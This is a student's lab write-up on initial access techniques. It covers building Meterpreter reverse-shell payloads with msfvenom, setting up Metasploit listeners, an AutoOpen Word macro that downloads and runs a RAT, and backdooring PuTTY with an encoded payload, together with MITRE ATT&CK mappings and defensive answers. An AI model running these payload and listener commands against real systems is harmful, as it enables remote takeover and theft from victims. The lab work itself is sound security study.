# Initial Access and Execution Techniques

## Overview

After completing this lab, I was able to:

- Create and embed malicious macros in Microsoft Office documents to deliver payloads.
- Backdoor legitimate Windows executables to maintain remote access.
- Use compromised credentials with Metasploit's PsExec module to establish remote access.
- Enumerate a compromised Windows host using Meterpreter and identify information that could assist with lateral movement.
- Establish access through Remote Desktop Protocol (RDP) using compromised credentials.
- Document each technique with command output, screen recordings, and explanations of its value to an attacker.

## Task 1

### Commands

```bash
# Create the RAT payload
msfvenom -p windows/meterpreter/reverse_http LHOST=10.0.17.44 LPORT=6666 -f exe > RAT.exe
```

```bash
# Start Metasploit
msfconsole -q

# Configure the listener
use exploit/multi/handler
set payload windows/meterpreter/reverse_http
set LHOST 10.0.17.44
set LPORT 6666
exploit -j
```
video:

"insert video"

To access the shell once its connected 
```bash
sessions
sessions <current session number>
shell
```

## How This Macro Achieves Code Execution

The `AutoOpen` macro causes Microsoft Word to automatically execute the VBA code when the document is opened. Once the macro runs, it downloads `RAT.exe` from the Kali machine, saves the executable to the document directory, and then launches the file.

## MITRE ATT&CK Technique IDs

This attack uses several MITRE ATT&CK techniques:

- **T1566.001 – Phishing: Spearphishing Attachment**  
  The malicious Word document is used as the delivery method.

- **T1204.002 – User Execution: Malicious File**  
  Execution begins when the user opens the malicious document.

- **T1059.005 – Command and Scripting Interpreter: Visual Basic**  
  VBA is used to execute the macro code within Microsoft Word.

- **T1105 – Ingress Tool Transfer**  
  The macro downloads `RAT.exe` from a remote system onto the victim machine.

## Questions

### Why is the `AutoOpen` macro name significant?

`AutoOpen` is a special Microsoft Word macro name that causes the associated VBA code to run automatically when the document is opened. This removes the need for the user to manually start the macro after opening the file.

### What defensive measures can organizations implement to block macro-based attacks?

Organizations can use Group Policy to restrict or disable macros across Microsoft Office applications. Macros should only be allowed when they are specifically required, and organizations can further reduce risk by permitting only trusted or digitally signed macros.


# Task 2 – Backdooring a Legitimate Executable

## Commands Used

```bash
# Download the legitimate PuTTY executable
wget http://the.earth.li/~sgtatham/putty/latest/x86/putty.exe
```

```bash
# Create a modified PuTTY executable containing the Meterpreter payload
msfvenom -a x86 --platform windows -x putty.exe -k \
-p windows/meterpreter/reverse_tcp \
LHOST=10.0.17.44 LPORT=6666 \
-e x86/shikata_ga_nai \
-f exe -o backdoor-putty.exe
```

```bash
# Start Metasploit
msfconsole -q

# Configure the listener
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.0.17.44
set LPORT 6666
exploit -j
```

## Video

**[Insert BackdoorPutty.mp4 here]**

## How This Technique Achieves Persistence and Evasion

This technique does **not provide persistence by itself**. If the victim closes the malicious process or restarts the computer, the Meterpreter session will normally be lost. Additional persistence mechanisms, such as a startup entry, scheduled task, service, or another automatic execution method, would be required to reconnect after a reboot.

The primary evasion technique demonstrated here is hiding a malicious payload inside an otherwise legitimate executable. Because the modified program is based on PuTTY and may still appear or behave similarly to the legitimate application, a user may be less suspicious of it.

Encoding or modifying the payload can also change its byte pattern, which may interfere with simple signature-based detection. However, this does **not guarantee that modern antivirus or EDR software will fail to detect it**, since modern security products also analyze behavior, reputation, signatures, and other indicators.

## MITRE ATT&CK Technique IDs

- **T1027 – Obfuscated Files or Information**  
  Payload encoding or modification can make the malicious content more difficult to identify using simple static signatures.

- **T1027.009 – Embedded Payloads**  
  The Meterpreter payload is embedded inside an otherwise legitimate executable. :chatgpt-content-reference{index="1"}

- **T1204.002 – User Execution: Malicious File**  
  The user must execute the modified executable for the malicious payload to run. :chatgpt-content-reference{index="2"}

- **T1036.005 – Masquerading: Match Legitimate Resource Name or Location**  
  Presenting the modified executable as PuTTY can make it appear to be legitimate software. :chatgpt-content-reference{index="3"}

## Questions

### Why can backdoored executables be difficult for antivirus software to detect?

A backdoored executable may retain much of the legitimate program's original structure and functionality while containing additional malicious code. Modifying or encoding the payload can also change its static signature.

However, antivirus software does not rely only on lists of known malicious files. Modern antivirus and EDR products can also detect suspicious behavior, unusual network connections, modified executables, reputation problems, and other indicators. Because of this, backdooring a legitimate executable does not guarantee successful evasion.

### How could an attacker distribute a backdoored executable at scale?

An attacker could disguise the modified executable as legitimate software and distribute it through methods such as malicious download sites, phishing messages, compromised websites, or tampered software packages. The goal would be to convince users that they are installing a legitimate application when they are actually executing a modified version.

### What is the risk of using unsigned or unverified software from third-party sources?

Software obtained from untrusted or unverified sources may have been modified to contain malware, including trojans, credential stealers, ransomware, or remote-access tools. Running compromised software could result in unauthorized access, data theft, malware spreading across the network, or additional systems being compromised.

Verifying digital signatures, hashes, and the software's original download source helps reduce this risk.